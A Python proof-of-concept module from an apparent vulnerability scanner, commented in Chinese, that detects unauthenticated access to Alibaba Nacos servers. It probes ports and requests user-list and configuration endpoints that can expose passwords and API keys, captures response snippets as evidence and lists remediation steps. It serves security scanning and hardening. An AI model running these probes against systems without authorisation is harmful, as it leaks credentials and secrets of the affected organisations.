"""Nacos 未授权访问检测 POC

阿里系配置中心未授权检测。Nacos 默认无认证，国内企业暴露面极大。
可读取所有配置项（含数据库密码、API密钥等）+ 查看用户列表。
"""

import asyncio
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class NacosUnauthPOC(BasePOC):
    tags = ["nacos", "alibaba", "java", "info_leak", "devops"]
    name = "Nacos 未授权访问"
    severity = SEVERITY_CRITICAL
    category = "未授权访问"

    PORTS = [8848, 8849, 7848, 80, 8080, 443, 8443]

    ENDPOINTS = [
        # 用户列表（最致命——可直接查看、添加、删除用户）
        (
            "/nacos/v1/auth/users?pageNo=1&pageSize=10",
            ["username", "password", "pageItems", "totalCount"],
            "用户列表（可获取所有账号密码）"
        ),
        # 配置列表
        (
            "/nacos/v1/cs/configs?pageNo=1&pageSize=10",
            ["configs", "dataId", "group", "content"],
            "配置列表（含数据库密码等）"
        ),
        # 服务列表
        (
            "/nacos/v1/ns/service/list?pageNo=1&pageSize=10",
            ["services", "groupName", "name", "healthChecker"],
            "服务列表"
        ),
        # 命名空间
        (
            "/nacos/v1/console/namespaces",
            ["namespace", "namespaceShowName", "configCount", "quota"],
            "命名空间列表"
        ),
        # 服务健康
        (
            "/nacos/v1/ns/upgrade/ops/metrics",
            ["service", "subscriber", "publisher", "instance"],
            "服务指标"
        ),
        # 短路径版本（部分版本路径不同）
        (
            "/v1/auth/users?pageNo=1&pageSize=10",
            ["username", "password", "pageItems"],
            "用户列表（短路径）"
        ),
        (
            "/v1/cs/configs?pageNo=1&pageSize=10",
            ["configs", "dataId", "group"],
            "配置列表（短路径）"
        ),
    ]

    # Nacos 指纹路径
    FINGERPRINT_PATHS = [
        ("/nacos/v1/console/server/state", ["nacos", "version", "up"]),
        ("/nacos/index.html", ["nacos", "Nacos"]),
    ]

    async def check(self) -> Optional[bool]:
        host = self.target.host

        async def _probe_port(port: int) -> list:
            scheme = "https" if port in (443, 8443) else "http"
            base = f"{scheme}://{host}:{port}"
            found = []

            # 先指纹确认
            is_nacos = False
            for fpath, keywords in self.FINGERPRINT_PATHS:
                try:
                    resp = await self.http.get(f"{base}{fpath}", use_cache=False)
                except Exception:
                    continue
                if resp and resp.get("status") == 200:
                    text = resp.get("text", "")
                    if any(kw.lower() in text.lower() for kw in keywords):
                        is_nacos = True
                        found.append({"url": f"{base}{fpath}", "desc": "Nacos 指纹确认",
                                      "match_count": 2, "snippet": text[:200]})
                        break

            # 探测敏感端点
            for path, keywords, desc in self.ENDPOINTS:
                try:
                    resp = await self.http.get(f"{base}{path}", use_cache=False)
                except Exception:
                    continue
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)
                if status == 200 and len(text) > 50:
                    match_count = sum(1 for kw in keywords if kw.lower() in text.lower())
                    if match_count >= 2:
                        found.append({
                            "url": f"{base}{path}", "desc": desc,
                            "match_count": match_count,
                            "snippet": text[:300].replace("\n", " "),
                        })
            return found

        results = await asyncio.gather(*[_probe_port(p) for p in self.PORTS])
        all_findings = []
        for f in results:
            all_findings.extend(f)

        hit_count = len(all_findings)

        if hit_count >= 2:
            user_hit = any("users" in f["url"] for f in all_findings)
            config_hit = any("configs" in f["url"] for f in all_findings)

            detail_lines = [
                f"发现 Nacos 未授权访问，命中 {hit_count} 个端点："
            ]
            for f in all_findings:
                detail_lines.append(f"  - {f['url']} → {f['desc']}")

            if user_hit:
                detail_lines.append(
                    "\n可读取用户列表！攻击者可直接获取所有 Nacos 用户的用户名和密码，"
                    "包括 admin 账号。通过 Nacos 配置中心可进一步获取数据库密码、API 密钥等。"
                )
            if config_hit:
                detail_lines.append(
                    "\n可读取配置列表！Nacos 中可能存储数据库密码、Redis 密码、"
                    "第三方 API 密钥等敏感配置。"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=f"{host}:{all_findings[0]['url'].split('://')[1].split('/')[0] if all_findings else host}",
                detail="\n".join(detail_lines),
                evidence=all_findings[0]["snippet"] if all_findings else "",
                solution=(
                    "1. Nacos 2.0+ 启用认证：nacos.core.auth.enabled=true\n"
                    "2. 设置强密码（默认密钥在 application.properties 中，必须修改）\n"
                    "3. 配置 nacos.core.auth.server.identity.key 和 value\n"
                    "4. 防火墙限制 8848 端口仅允许内部访问\n"
                    "5. 升级 Nacos 到最新版本，修复已知漏洞"
                ),
            ))
            return True

        if hit_count == 1:
            f = all_findings[0]
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}（疑似）",
                severity=SEVERITY_HIGH,
                target=f["url"],
                detail=f"可疑 Nacos 暴露: {f['desc']}",
                evidence=f["snippet"],
                solution="确认 Nacos 是否需要认证，启用安全配置",
            ))
            return True

        return None
